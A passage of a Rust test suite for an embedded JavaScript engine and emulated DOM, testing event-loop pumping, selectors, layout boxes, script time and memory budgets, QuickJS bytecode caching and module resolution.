        let ends: Vec<_> = std::fs::read_dir(test_code_cache()).unwrap().flatten().map(|e| e.file_name().to_string_lossy().into_owned()).filter(|n| n.contains(&"03".repeat(16))).collect();
        #[cfg(unix)]
        assert!(ends.iter().any(|name| name.starts_with("latin1-")), "{ends:?}");
        assert!(!ends.is_empty());
    }
}

thread_local! {
    /// What the rule of the test above says this thread's page is: the site of 16 such bytes, every page's for 0.
    static SITE: std::cell::Cell<u8> = const { std::cell::Cell::new(0) };
}

#[test]
fn a_pump_gives_the_host_its_turn_after_its_slice_and_an_idle_callbacks_time_runs_out() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    // Three tasks of 60 ms each (window.postMessage: how VS Code yields to the browser): each is past the 50 ms slice
    // alone, by the clock the pump reads too, so every pump runs one and says it is due again at once while some are
    // left (the host draws a frame between them), whatever Date.now's step (15.6 ms on Windows) or a preemption adds.
    // (Tasks shorter than the slice made the count per pump depend on the machine's load.)
    w.eval(
        "var ran = []; addEventListener('message', (e) => { const end = Date.now() + 60; while (Date.now() < end) {} ran.push(e.data); });
         postMessage(1, '*'); postMessage(2, '*'); postMessage(3, '*');",
    );
    assert_eq!(w.call("__lily_pump", "5"), "5");
    assert_eq!(w.eval("ran.join()"), "1");
    assert_eq!(w.call("__lily_pump", "5"), "5");
    assert_eq!(w.eval("ran.join()"), "1,2");
    assert_eq!(w.call("__lily_pump", "5"), "");
    assert_eq!(w.eval("ran.join()"), "1,2,3");
    // An idle callback's time remaining is at most its 10 ms period and falls to 0 once that much real time has passed
    // (a loop working while it lasts stops, and asks again). Bounds only: a clock step between the period's start and the
    // first question may already have used it up.
    w.eval(
        "var left = []; requestIdleCallback((d) => { const first = d.timeRemaining(); left.push(first >= 0 && first <= 10);
                                                    const end = Date.now() + 15; while (Date.now() < end) {} left.push(d.timeRemaining()); });",
    );
    w.call("__lily_pump", "10");
    assert_eq!(w.eval("left.join()"), "true,0");
}

#[test]
fn selectors_html_classes_and_styles() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    assert_eq!(w.eval("document.querySelectorAll('body > div#outer button:first-child b, p.a.b').length"), "2");
    assert_eq!(w.eval("document.querySelector('[onclick*=inline] > :nth-child(1)').id"), "go");
    assert_eq!(w.eval("document.querySelector('p:not(.c)').matches('.b')"), "true");
    assert_eq!(w.eval("try { document.querySelector('##') } catch (e) { e.name }"), "SyntaxError");
    w.eval("const p = document.getElementById('label'); p.classList.add('c'); p.classList.remove('a'); p.style.backgroundColor = 'red';");
    assert_eq!(w.eval("p.getAttribute('class') + '|' + p.getAttribute('style')"), "b c|background-color: red;"); // as Edge writes it
    w.eval("document.getElementById('outer').innerHTML = '<ul><li>1</li><li class=\"x\">2 &amp; 3</li></ul><br>'");
    assert_eq!(w.eval("document.getElementById('outer').innerHTML"), "<ul><li>1</li><li class=\"x\">2 &amp; 3</li></ul><br>");
    assert_eq!(w.eval("document.querySelector('li.x').textContent"), "2 & 3");
    assert_eq!(w.eval("document.getElementById('label').getBoundingClientRect().width"), "30");
}

/// `getClientRects`: the boxes the host gives, one for each line an inline element is on, for the element and for a range over
/// it; none for one that has no box or is in no document; its border box from a host that does not know its lines.
#[test]
fn client_rects_are_the_boxes_an_element_is_on() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    let rects = |of: &str| w.eval(&format!("Array.from({of}.getClientRects(), (r) => [r.x, r.y, r.width, r.height, r instanceof DOMRect].join()).join(' ')"));
    assert_eq!(rects("document.getElementById('go')"), "10,180,20,10,true 0,190,30,10,true");
    assert_eq!(rects("document.getElementById('outer')"), "");
    assert_eq!(rects("document.getElementById('label')"), "10,20,30,40,true");
    assert_eq!(rects("document.createElement('p')"), "");
    let range = "(() => { const r = document.createRange(); r.selectNode(document.getElementById('go')); return r; })()";
    assert!(rects(range).starts_with("10,180,20,10,true 0,190,30,10,true"), "{}", rects(range));
}

#[test]
fn a_custom_elements_name_needs_a_hyphen_after_its_lowercase_letter() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    // (The HTML Standard's valid custom element name: a lowercase ASCII letter first, then at least one hyphen.)
    let define = |name: &str| w.eval(&format!("try {{ customElements.define('{name}', class extends HTMLElement {{}}); 'defined' }} catch (e) {{ e.name }}"));
    for name in ["frog", "f", "frog.pond", "Frog-pond", "-frog", "1-frog", "font-face"] {
        assert_eq!(define(name), "SyntaxError", "{name}");
    }
    for name in ["frog-pond", "frog-", "f-1", "frog--pond", "frog-é"] {
        assert_eq!(define(name), "defined", "{name}");
    }
    assert_eq!(w.eval("[document.createElement('toad') instanceof HTMLUnknownElement, document.createElement('toad-x') instanceof HTMLUnknownElement].join()"), "true,false");
}

#[test]
fn inner_text_has_no_spaces_around_its_lines_nor_a_line_break_at_either_end() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval("const box = document.createElement('div'); document.body.append(box); box.innerHTML = '<div>  one  </div>  two  <br>  three  <div> </div>';");
    // (As Edge gives it: a block's text on its own line, <br> a line break, no space or break left at the ends.)
    assert_eq!(w.eval("JSON.stringify(box.innerText)"), r#""one\ntwo\nthree""#);
}

#[test]
fn rel_lists_say_the_keywords_they_support_and_other_token_lists_throw() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    // (Claude's page and Vite's module preload polyfill ask a link's relList as they load: it threw for every token.)
    w.eval("const link = document.createElement('link'), a = document.createElement('a'), form = document.createElement('form');");
    assert_eq!(w.eval("['modulepreload', 'preload', 'stylesheet', 'ICON', 'noopener', 'bogus'].map((t) => link.relList.supports(t)).join()"), "true,true,true,true,false,false");
    assert_eq!(w.eval("['noopener', 'noreferrer', 'opener', 'preload'].map((t) => a.relList.supports(t)).join()"), "true,true,true,false");
    assert_eq!(w.eval("[form.relList.supports('noreferrer'), document.createElement('area').relList.supports('opener')].join()"), "true,true");
    for list in ["link.sizes", "document.body.classList", "link.blocking"] {
        assert_eq!(w.eval(&format!("try {{ {list}.supports('x'); 'none' }} catch (e) {{ e.name }}")), "TypeError", "{list}");
    }
    // (The list is the element's rel attribute all the same.)
    assert_eq!(w.eval("link.relList.add('preload'); link.getAttribute('rel') + '|' + link.relList.value"), "preload|preload");
}

#[test]
fn an_endless_script_is_stopped_and_the_world_goes_on() {
    let w = World::new();
    unsafe { lfjs_set_budget(w.js, 50) };
    let code = "for (;;) {}";
    let status = unsafe { lfjs_eval(w.js, code.as_ptr().cast(), code.len(), c"loop.js".as_ptr(), 0) };
    assert_eq!(status, LFJS_INTERRUPTED);
    assert_eq!(w.eval("1 + 1"), "2");
}

/// How a script of a world of its own ends, of this memory and with this time: its status, its error. (A world each: what V8 optimizes,
/// and when, depends on what ran before.)
#[cfg(feature = "v8")]
fn ended(code: &str, memory: usize, budget: u32) -> (c_int, String) {
    let w = World::with_memory(memory);
    unsafe { lfjs_set_budget(w.js, budget) };
    let code = format!("{{ {code} }}");
    let status = unsafe { lfjs_eval(w.js, code.as_ptr().cast(), code.len(), c"loop.js".as_ptr(), 0) };
    (status, w.error())
}

/// A loop that never ends is stopped at its time, whatever it does at each turn: once V8's last optimizer had unrolled it, one that
/// makes an array of a thousand, or sorts one, was not.
#[test]
#[cfg(feature = "v8")]
fn a_loop_is_stopped_at_its_time_whatever_it_does() {
    for code in [
        "for (;;) globalThis.last = new Array(1000)",
        "for (;;) globalThis.last = new Array(1000).fill(0)",
        "for (let i = 0; i < 1e13; i++) globalThis.last = new Array(1000)",
        "let n = 0; do { globalThis.last = new Array(300).fill(n) } while (++n)",
        "let n = 0; while (true) { const a = new Array(500); a[0] = n++; globalThis.last = a }",
        "const make = Array.bind(null, 1000); for (;;) globalThis.last = make()",
        "const a = Array.from({ length: 1000 }, (_, i) => i); for (;;) a.sort((x, y) => y - x)",
        "const work = (n) => { for (let i = 0; i < n; i++) globalThis.last = new Array(1000) }; for (let k = 0; k < 20000; k++) work(3); work(Infinity)",
        "for (;;) for (let i = 0; i < 4; i++) for (let j = 0; j < 4; j++) globalThis.last = new Array(1000)",
        "const o = {}; for (let n = 0;; n++) o[n & 1023] = { n, a: new Array(200) }",
        "const a = new Float64Array(1024); for (;;) for (let i = 0; i < 1024; i++) a[i] += i * 0.5",
        "let s = ''; for (;;) { s += 'x'; if (s.length > 1e5) s = '' }",
        "let x = 0; for (;;) x = (x * 31 + 7) | 0",
    ] {
        let (status, error) = ended(code, 64 << 20, 300);
        assert_eq!(status, LFJS_INTERRUPTED, "{code}: {error}");
        assert!(!error.contains("memory"), "{code}: {error}");
    }
}

/// So is one that keeps all it makes, at its memory: it went on to all that the computer had.
#[test]
#[cfg(feature = "v8")]
fn a_loop_is_stopped_at_its_memory_whatever_it_keeps() {
    for (code, says) in [
        ("const kept = []; for (;;) kept.push(new Array(1000))", "out of memory"),
        ("const kept = []; for (;;) kept.push(new Array(1000).fill(0).map((_, i) => ({ i })))", "out of memory"),
        ("const kept = {}; for (let n = 0;; n++) kept['k' + n] = new Array(100)", "out of memory"),
        ("const kept = []; for (;;) for (let i = 0; i < 4; i++) for (let j = 0; j < 4; j++) kept.push(new Array(500))", "out of memory"),
        // (What its host's memory holds is refused, and the script told.)
        ("const kept = []; for (;;) kept.push(new Float64Array(1000))", "allocation failed"),
        ("let s = ''; for (let n = 0;; n++) { s += n; if (n % 200000 === 0) s.charCodeAt(0) }", ""),
    ] {
        // (Its time is the net of this test: a loop that passed its memory would take all there is.)
        let (status, error) = ended(code, 64 << 20, 20_000);
        assert!(status != LFJS_OK && error.contains(says) && !error.contains("ran for"), "{code}: {status} {error}");
    }
}

/// Wherever a page writes an endless loop that nothing stops (V8 unrolled it), its process ends: at the top of a script, which a native
/// function runs as the page loads, as in a timer. Each place in a process of its own.
#[test]
#[cfg(all(feature = "v8", unix))]
fn an_endless_script_ends_its_process_wherever_it_is_written() {
    const HERE: &str = "LILYFRAME_TEST_ENDLESS";
    const LOOP: &str = "for (;;) globalThis.last = new Array(1000)";
    let Ok(script) = std::env::var(HERE) else {
        let name = concat!(module_path!(), "::an_endless_script_ends_its_process_wherever_it_is_written").split_once("::").unwrap().1;
        let frame = "const f = document.createElement('iframe'); document.body.append(f);";
        let places = [
            ("the top of a script", LOOP.to_string()),
            ("a module", format!("module {LOOP}")),
            ("what import() gives", format!("import('data:text/javascript,{}')", LOOP.replace(' ', "%20"))),
            ("a promise", format!("Promise.resolve().then(() => {{ {LOOP} }})")),
            ("a microtask", format!("queueMicrotask(() => {{ {LOOP} }})")),
            ("a refused promise", format!("addEventListener('unhandledrejection', () => {{ {LOOP} }}); Promise.reject(1)")),
            ("a timer", format!("setTimeout(() => {{ {LOOP} }}, 1)")),
            ("a frame", format!("requestAnimationFrame(() => {{ {LOOP} }})")),
            ("an event", format!("document.body.addEventListener('click', () => {{ {LOOP} }}); setTimeout(() => document.body.click(), 1)")),
            ("an attribute", format!("document.body.setAttribute('onclick', '{LOOP}'); document.body.click()")),
            ("a script the page adds", format!("const s = document.createElement('script'); s.textContent = '{LOOP}'; document.body.append(s)")),
            ("an iframe's window", format!("{frame} f.contentWindow.eval('{LOOP}')")),
            ("an iframe's timer", format!("{frame} f.contentWindow.setTimeout(f.contentWindow.Function('{LOOP}'), 1)")),
            ("javascript:", format!("const a = document.createElement('a'); a.href = 'javascript:{LOOP}'; document.body.append(a); a.click()")),
            ("an observer", format!("new MutationObserver(() => {{ {LOOP} }}).observe(document.body, {{ attributes: true }}); document.body.id = 'x'")),
            ("a new element's class", format!("customElements.define('a-b', class extends HTMLElement {{ connectedCallback() {{ {LOOP} }} }}); document.body.append(document.createElement('a-b'))")),
        ];
        let (mut by_the_last_resort, mut wrong) = (0, Vec::new());
        for (place, script) in places {
            let mut child = std::process::Command::new(std::env::current_exe().unwrap())
                .args([name, "--exact", "--nocapture", "--test-threads", "1"])
                .env(HERE, script)
                .env("LFJS_V8_FLAGS", "--turboshaft-loop-unrolling")
                .stdout(std::process::Stdio::piped())
                .stderr(std::process::Stdio::null())
                .spawn()
                .unwrap();
            let began = std::time::Instant::now();
            let code = loop {
                if let Some(status) = child.try_wait().unwrap() {
                    break status.code();
                }
                if began.elapsed().as_secs() > 60 {
                    child.kill().unwrap();
                    child.wait().unwrap();
                    break None;
                }
                std::thread::sleep(std::time::Duration::from_millis(20));
            };
            let mut said = String::new();
            std::io::Read::read_to_string(&mut child.stdout.take().unwrap(), &mut said).unwrap();
            let ended = code == Some(41) && said.contains("ended 1 300");
            by_the_last_resort += usize::from(ended);
            // (V8 may stop one all the same: it is not always unrolled in time.)
            if !ended && !said.contains("stopped by V8") {
                wrong.push(format!("{place}: {code:?} {}", said.trim()));
            }
        }
        println!("{by_the_last_resort} by the last resort, the others by V8");
        assert!(wrong.is_empty(), "{wrong:#?}");
        assert!(by_the_last_resort >= 8, "{by_the_last_resort}: the others were stopped by V8");
        return;
    };
    unsafe extern "C" fn end(_: *mut c_void, why: c_int, amount: u64) {
        println!("ended {why} {amount}");
        unsafe { libc::_exit(40 + why) };
    }
    unsafe { lfjs_set_last_resort(end, std::ptr::null_mut()) };
    let w = World::new();
    unsafe { lfjs_set_budget(w.js, 300) };
    let (kind, script) = script.strip_prefix("module ").map_or(("{}", script.as_str()), |script| (r#"{"type":"module"}"#, script));
    let page = r##"{"href":"file:///site/page.html","viewport":[400,300,1],"document":{"i":0,"t":"#document","c":[{"i":1,"t":"html","a":{},"c":[{"i":2,"t":"head","a":{},"c":[]},{"i":3,"t":"body","a":{},"c":[{"i":4,"t":"script","a":KIND,"r":CODE}]}]}]}}"##;
    let page = page.replace("KIND", kind).replace("CODE", &format!("{script:?}"));
    let mut stopped = false;
    let mut call = |name: &std::ffi::CStr, arg: &str| stopped |= unsafe { lfjs_call(w.js, name.as_ptr(), arg.as_ptr().cast(), arg.len()) } == LFJS_INTERRUPTED;
    call(c"__lily_load", &page);
    call(c"__lily_run", "");
    for now in 1..60 {
        call(c"__lily_pump", &(now * 20).to_string());
    }
    println!("{}", if stopped { "stopped by V8" } else { "the loop never ran" });
}

/// `alert`, `confirm` and `prompt` wait for the user and give their answer; that time is not the script's, which its budget
/// stops all the same afterwards.
#[test]
fn a_script_waits_for_the_users_answer() {
    let mut w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    unsafe { lfjs_set_budget(w.js, 60) };
    w.host.message = Some("1");
    assert_eq!(w.eval("String([alert('a\\r\\nb'), alert(), alert(undefined), confirm('Sure?')])"), ",,,true");
    let asked: Vec<&str> = w.host.asked.iter().filter(|(op, _)| op == "message").map(|(_, arg)| arg.as_str()).collect();
    assert!(asked[0].contains(r#""kind":"alert""#) && asked[0].contains(r#""text":"a\nb""#) && !asked[0].contains("value"), "{}", asked[0]);
    // (Its title is the host's to say: the words for a page without one alone.)
    assert!(asked[0].contains(r#""untitled":""#) && !asked[0].contains(r#""title":"#), "{}", asked[0]);
    assert!(asked[1].contains(r#""text":"""#) && asked[2].contains(r#""text":"undefined""#), "{asked:?}");
    w.host.message = Some("1Ann, 3");
    assert_eq!(w.eval("prompt('Who?', 'me') + (document.querySelectorAll('*').length > 5)"), "Ann, 3true");
    assert!(w.host.asked.last().unwrap().1.contains(r#""value":"me""#), "{:?}", w.host.asked.last());
    w.host.message = Some("1");
    assert_eq!(w.eval("prompt('Who?') === ''"), "true");
    w.host.message = Some("0");
    assert_eq!(w.eval("String([confirm(), prompt('Who?')])"), "false,");
    let code = "confirm('Go on?'); for (;;) {}";
    assert_eq!(unsafe { lfjs_eval(w.js, code.as_ptr().cast(), code.len(), c"loop.js".as_ptr(), 0) }, LFJS_INTERRUPTED);
    // Nobody there: the console says what was asked, and the script goes on as if it had been closed.
    w.host.message = None;
    assert_eq!(w.eval("String([confirm('Delete?'), prompt('Who?') === null])"), "false,true");
    assert!(w.host.console.iter().any(|l| l.contains("confirm: Delete?")), "{:?}", w.host.console);
}

#[test]
fn a_real_npm_library_counts_up_in_the_emulated_dom() {
    // countup.js 2.10.1 (MIT, no dependency): getElementById, innerHTML, tagName, requestAnimationFrame.
    const COUNTER: &str = r##"{"href":"file:///site/count.html","document":{"i":0,"t":"#document","c":[
     {"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[
      {"i":3,"t":"span","a":{"id":"n"},"c":[{"i":4,"x":"0"}]},
      {"i":5,"t":"script","a":{"src":"countUp.umd.js"},"r":""},
      {"i":6,"t":"script","a":{},"r":"var counter = new countUp.CountUp('n', 1234, { duration: 1 }); counter.start(() => console.log('done', document.getElementById('n').textContent));"}
     ]}]}]}}"##;
    let w = World::new();
    w.call("__lily_load", COUNTER);
    w.call("__lily_run", "");
    assert_eq!(w.eval("typeof countUp.CountUp"), "function");
    // A frame every 16 ms, on the host's clock, until no timer is left.
    let mut now = 0;
    let mut frames = 0;
    while !w.call("__lily_pump", &now.to_string()).is_empty() && frames < 200 {
        now += 16;
        frames += 1;
    }
    assert_eq!(w.eval("document.getElementById('n').textContent"), "1,234");
    assert!(w.host.console.iter().any(|m| m.contains("done 1,234")), "{:?}", w.host.console);
    assert!((60..=70).contains(&frames), "{frames} frames");
    // What the host gets: the span's content replaced, frame after frame, ending with 1,234.
    let changes = w.call("__lily_mutations", "");
    assert!(changes.contains(r#"{"o":"remove","p":3,"i":4}"#), "{changes}");
    assert!(changes.ends_with(r#""x":"1,234"}}]"#), "{}", &changes[changes.len() - 120..]);
}

const COUNTUP: &str = include_str!("../tests/npm/countup.js-2.10.1/countUp.umd.js");

/// A script's bytecode envelope, compiled in a world of its own (as a build does).
// QuickJS's bytecode envelopes (V8 has none)
#[cfg(not(feature = "v8"))]
fn compile(code: &str, flags: u32) -> Vec<u8> {
    let w = World::new();
    let status = unsafe { lfjs_compile_to_bytecode(w.js, code.as_ptr().cast(), code.len(), c"lib.js".as_ptr(), flags) };
    assert_eq!(status, LFJS_OK, "{}", w.error());
    let mut length = 0usize;
    let p = unsafe { lfjs_text(w.js, &mut length) };
    unsafe { std::slice::from_raw_parts(p as *const u8, length).to_vec() }
}

// QuickJS's bytecode envelopes (V8 has none)
#[cfg(not(feature = "v8"))]
#[test]
fn a_pages_script_runs_from_its_bytecode_instead_of_its_source() {
    let envelope = compile(COUNTUP, LFJS_BYTECODE_STRIP);
    assert_eq!(&envelope[..8], b"LFJSBC\0\x01");
    assert_eq!(&envelope[12..12 + ENGINE.1.len()], ENGINE.1);
    assert_eq!(u64::from_le_bytes(envelope[28..36].try_into().unwrap()), unsafe { lfjs_source_hash(COUNTUP.as_ptr().cast(), COUNTUP.len()) });
    // The same page as the countup test, its library given as bytecode: the source is still read (it names the
    // bytecode), never parsed.
    let w = World::trusted();
    assert_eq!(unsafe { lfjs_load_bytecode(w.js, envelope.as_ptr(), envelope.len()) }, LFJS_OK);
    const COUNTER: &str = r##"{"href":"file:///site/count.html","document":{"i":0,"t":"#document","c":[
     {"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[
      {"i":3,"t":"span","a":{"id":"n"},"c":[{"i":4,"x":"0"}]},
      {"i":5,"t":"script","a":{"src":"countUp.umd.js"},"r":""},
      {"i":6,"t":"script","a":{},"r":"new countUp.CountUp('n', 1234, { duration: 1 }).start();"}
     ]}]}]}}"##;
    w.call("__lily_load", COUNTER);
    w.call("__lily_run", "");
    assert_eq!(unsafe { lfjs_bytecode_hits(w.js) }, 1);
    let mut now = 0;
    while !w.call("__lily_pump", &now.to_string()).is_empty() && now < 4000 {
        now += 16;
    }
    assert_eq!(w.eval("document.getElementById('n').textContent"), "1,234");
    // Stripped: no source text to show.
    assert!(!w.eval("String(countUp.CountUp)").contains("formattingFn"));
}

// QuickJS's bytecode envelopes (V8 has none)
#[cfg(not(feature = "v8"))]
#[test]
fn bytecode_of_another_quickjs_damaged_or_of_another_source_is_not_used() {
    let envelope = compile("var answer = 42;", 0);
    let w = World::trusted();
    let mut other_engine = envelope.clone();
    other_engine[16] = b'9';
    assert_eq!(unsafe { lfjs_load_bytecode(w.js, other_engine.as_ptr(), other_engine.len()) }, LFJS_BAD_BYTECODE);
    let mut damaged = envelope.clone();
    let last = damaged.len() - 1;
    damaged[last] ^= 0x55;
    assert_eq!(unsafe { lfjs_load_bytecode(w.js, damaged.as_ptr(), damaged.len()) }, LFJS_BAD_BYTECODE);
    assert_eq!(unsafe { lfjs_run_bytecode(w.js, b"not an envelope".as_ptr(), 15) }, LFJS_BAD_BYTECODE);
    // Given, but the page's script changed since: its source runs.
    assert_eq!(unsafe { lfjs_load_bytecode(w.js, envelope.as_ptr(), envelope.len()) }, LFJS_OK);
    assert_eq!(w.eval("var answer = 43; answer"), "43");
    assert_eq!(unsafe { lfjs_bytecode_hits(w.js) }, 0);
    assert_eq!(w.eval("var answer = 42;"), "");
    assert_eq!(unsafe { lfjs_bytecode_hits(w.js) }, 1);
    assert_eq!(w.eval("answer"), "42");
}

// QuickJS's bytecode envelopes (V8 has none)
#[cfg(not(feature = "v8"))]
#[test]
fn a_modules_bytecode_runs_and_a_script_keeps_its_debug_information_unless_stripped() {
    let module = compile("export const x = 20; globalThis.fromModule = x * 2 + 2;", LFJS_BYTECODE_MODULE | LFJS_BYTECODE_STRIP);
    let w = World::trusted();
    assert_eq!(unsafe { lfjs_run_bytecode(w.js, module.as_ptr(), module.len()) }, LFJS_OK, "{}", w.error());
    assert_eq!(w.eval("fromModule"), "42");
    let kept = compile("function named() { return 'body text'; }", 0);
    let stripped = compile("function named() { return 'body text'; }", LFJS_BYTECODE_STRIP);
    assert!(stripped.len() < kept.len(), "{} vs {}", stripped.len(), kept.len());
    assert_eq!(unsafe { lfjs_run_bytecode(w.js, kept.as_ptr(), kept.len()) }, LFJS_OK);
    assert!(w.eval("String(named)").contains("body text"));
}

const COUNTER_MODULE: &str = "globalThis.counterRuns = (globalThis.counterRuns || 0) + 1; export let count = 0; export const add = () => ++count;";
const APP_MODULE: &str = "import { add, count } from './counter.js'; add(); add(); export const shown = () => count + ' ' + import.meta.url;";

// QuickJS's bytecode envelopes (V8 has none)
#[cfg(not(feature = "v8"))]
#[test]
fn modules_of_the_site_run_from_their_bytecode_once_each_with_their_imports() {
    // An inline module imports the site's /lib/app.js, which imports ./counter.js: as a build names them (their path in
    // the site), their bytecode serves; the counter module is evaluated once although two modules import it.
    let compile_module = |code: &str, name: &std::ffi::CStr| {
        let w = World::trusted();
        let status = unsafe { lfjs_compile_to_bytecode(w.js, code.as_ptr().cast(), code.len(), name.as_ptr(), LFJS_BYTECODE_STRIP | LFJS_BYTECODE_MODULE) };
        assert_eq!(status, LFJS_OK, "{}", w.error());
        let mut length = 0usize;
        let p = unsafe { lfjs_text(w.js, &mut length) };
        unsafe { std::slice::from_raw_parts(p as *const u8, length).to_vec() }
    };
    let counter = compile_module(COUNTER_MODULE, c"/lib/counter.js");
    let app = compile_module(APP_MODULE, c"/lib/app.js");
    let w = World::trusted();
    for e in [&counter, &app] {
        assert_eq!(unsafe { lfjs_load_bytecode(w.js, e.as_ptr(), e.len()) }, LFJS_OK);
    }
    const PAGE_WITH_MODULES: &str = r##"{"href":"file:///site/m.html","document":{"i":0,"t":"#document","c":[
     {"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[
      {"i":3,"t":"script","a":{"type":"module"},"r":"import { shown } from '/lib/app.js'; import { add } from '/lib/counter.js'; add(); globalThis.result = shown();"}
     ]}]}]}}"##;
    w.call("__lily_load", PAGE_WITH_MODULES);
    w.call("__lily_run", "");
    assert_eq!(w.eval("typeof result"), "string", "{:?}", w.host.console);
    assert_eq!(w.eval("result"), "3 file:///lib/app.js");
    assert_eq!(w.eval("counterRuns"), "1");
    assert_eq!(unsafe { lfjs_bytecode_hits(w.js) }, 2);
}

const MARKED: &str = "globalThis.fromMarked = (function () { return 7 * 6; })();";

// QuickJS's bytecode envelopes (V8 has none)
#[cfg(not(feature = "v8"))]
#[test]
fn a_host_answers_a_scripts_marker_instead_of_its_source_when_it_gave_its_bytecode() {
    // The 21.7 MB of VS Code's workbench need not cross the host, the DOM and QuickJS as text when its envelope is given:
    // the host answers "\0lfjsbc:" and the source's hash; a marker whose bytecode was not given is an error, not code.
    let envelope = compile(MARKED, LFJS_BYTECODE_STRIP);
    let w = World::trusted();
    assert_eq!(unsafe { lfjs_load_bytecode(w.js, envelope.as_ptr(), envelope.len()) }, LFJS_OK);
    const PAGE: &str = r##"{"href":"file:///site/marked.html","document":{"i":0,"t":"#document","c":[
     {"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[
      {"i":3,"t":"script","a":{"src":"marked.js"},"r":""},
      {"i":4,"t":"script","a":{"src":"unmarked.js"},"r":""}
     ]}]}]}}"##;
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    assert_eq!(w.eval("fromMarked"), "42", "{:?}", w.host.console);
    assert_eq!(unsafe { lfjs_bytecode_hits(w.js) }, 1);
    assert!(w.host.console.iter().any(|m| m.contains("the bytecode of") && m.contains("was not given")), "{:?}", w.host.console);
}

// quickjs-ng's alone: envelopes by file, functions read on their first call, a module read under another name.
#[cfg(not(any(feature = "bellard", feature = "v8")))]
#[test]
fn an_envelope_mapped_from_its_file_reads_each_functions_body_on_its_first_call() {
    // Functions under the script's own are read when first called (or when anything needs their body: toString), from
    // the envelope mapped from its file; one never called is never read.
    const SCRIPT: &str = "function outer(n) { function inner() { return n * 2; } return inner; }\n\
        function never() { return 'never read'; }\n\
        function named() { return 'body text'; }\n\
        globalThis.v = outer(21)();";
    let dir = std::env::temp_dir().join(format!("lfjs-mapped-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    for (flags, file) in [(LFJS_BYTECODE_STRIP, "stripped.lfjsbc"), (0, "kept.lfjsbc")] {
        let envelope = compile(SCRIPT, flags);
        let path = dir.join(file);
        std::fs::write(&path, &envelope).unwrap();
        let w = World::trusted();
        let c = CString::new(path.to_str().unwrap()).unwrap();
        assert_eq!(unsafe { lfjs_load_bytecode_file(w.js, c.as_ptr()) }, LFJS_OK);
        assert_eq!(w.eval(SCRIPT), "42", "{}", w.error());
        assert_eq!(unsafe { lfjs_bytecode_hits(w.js) }, 1);
        assert_eq!(w.eval("v"), "42");
        assert_eq!(w.eval("outer(5)()"), "10");
        if flags == 0 {
            assert!(w.eval("String(named)").contains("body text"));
        }
        assert_eq!(w.eval("typeof never"), "function");
        drop(w);
    }
    let missing = CString::new(dir.join("missing.lfjsbc").to_str().unwrap()).unwrap();
    let w = World::trusted();
    assert_eq!(unsafe { lfjs_load_bytecode_file(w.js, missing.as_ptr()) }, LFJS_BAD_BYTECODE);
    drop(w);
    std::fs::remove_dir_all(&dir).ok();
}

#[cfg(not(any(feature = "bellard", feature = "v8")))]
#[test]
fn a_desktop_hosts_modules_run_from_bytecode_built_under_the_sites_paths() {
    // The build names a site's modules by their path in the site (/lib/app.js); a desktop host's page is a file
    // (file:///C:/site/m.html), so it loads them under their file's path (/C:/site/lib/app.js). Same source, same hash:
    // the bytecode serves, and the module takes the name it is loaded under, so ./counter.js resolves beside it.
    let compile_module = |code: &str, name: &std::ffi::CStr| {
        let w = World::trusted();
        let status = unsafe { lfjs_compile_to_bytecode(w.js, code.as_ptr().cast(), code.len(), name.as_ptr(), LFJS_BYTECODE_STRIP | LFJS_BYTECODE_MODULE) };
        assert_eq!(status, LFJS_OK, "{}", w.error());
        let mut length = 0usize;
        let p = unsafe { lfjs_text(w.js, &mut length) };
        unsafe { std::slice::from_raw_parts(p as *const u8, length).to_vec() }
    };
    let counter = compile_module(COUNTER_MODULE, c"/lib/counter.js");
    let app = compile_module(APP_MODULE, c"/lib/app.js");
    let w = World::trusted();
    for e in [&counter, &app] {
        assert_eq!(unsafe { lfjs_load_bytecode(w.js, e.as_ptr(), e.len()) }, LFJS_OK);
    }
    const PAGE_ON_DISK: &str = r##"{"href":"file:///C:/site/m.html","document":{"i":0,"t":"#document","c":[
     {"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[
      {"i":3,"t":"script","a":{"type":"module"},"r":"import { shown } from './lib/app.js'; import { add } from './lib/counter.js'; add(); globalThis.result = shown();"}
     ]}]}]}}"##;
    w.call("__lily_load", PAGE_ON_DISK);
    w.call("__lily_run", "");
    assert_eq!(w.eval("typeof result"), "string", "{:?}", w.host.console);
    assert_eq!(w.eval("result"), "3 file:///C:/site/lib/app.js");
    assert_eq!(w.eval("counterRuns"), "1");
    assert_eq!(unsafe { lfjs_bytecode_hits(w.js) }, 2);
}

#[test]
fn module_specifiers_resolve_as_their_urls_do() {
    // The resolver's path arithmetic for plain relative specifiers and import.meta.url, against URL parsing, on an http
    // page and on file: pages (with a drive letter, which a path without one takes and which is never climbed past;
    // without one; with a host); then an import map whose key is a URL takes the specifier elsewhere.
    let expected = "(s, b) => { const u = new URL(s, new URL(b, location.href)); return u.hash ? u.href : u.pathname + u.search; }";
    let cases = [
        ("./b.js", "/lib/x/a.js"), ("../b.js", "/lib/x/a.js"), ("../../../../b.js", "/lib/x/a.js"), ("./", "/lib/a.js"),
        ("../", "/lib/x/a.js"), (".//b.js", "/lib/a.js"), ("./a/./b/../c.js", "/lib/a.js"), ("./b%2e.js", "/lib/a.js"),
        ("./b c.js", "/lib/a.js"), ("./b.js?x#y", "/lib/a.js"), ("./%2e%2e/b.js", "/lib/x/a.js"), ("../..", "/lib/x/a.js"),
        ("../../../b.js", "/C:/site/a.js"), ("./b.js", "/C:/a.js"), ("../b.js", "/C:/a.js"),
    ];
    for href in ["http://site.test/app/m.html", "file:///C:/site/m.html", "file:///m.html", "file://server/share/m.html"] {
        let w = World::new();
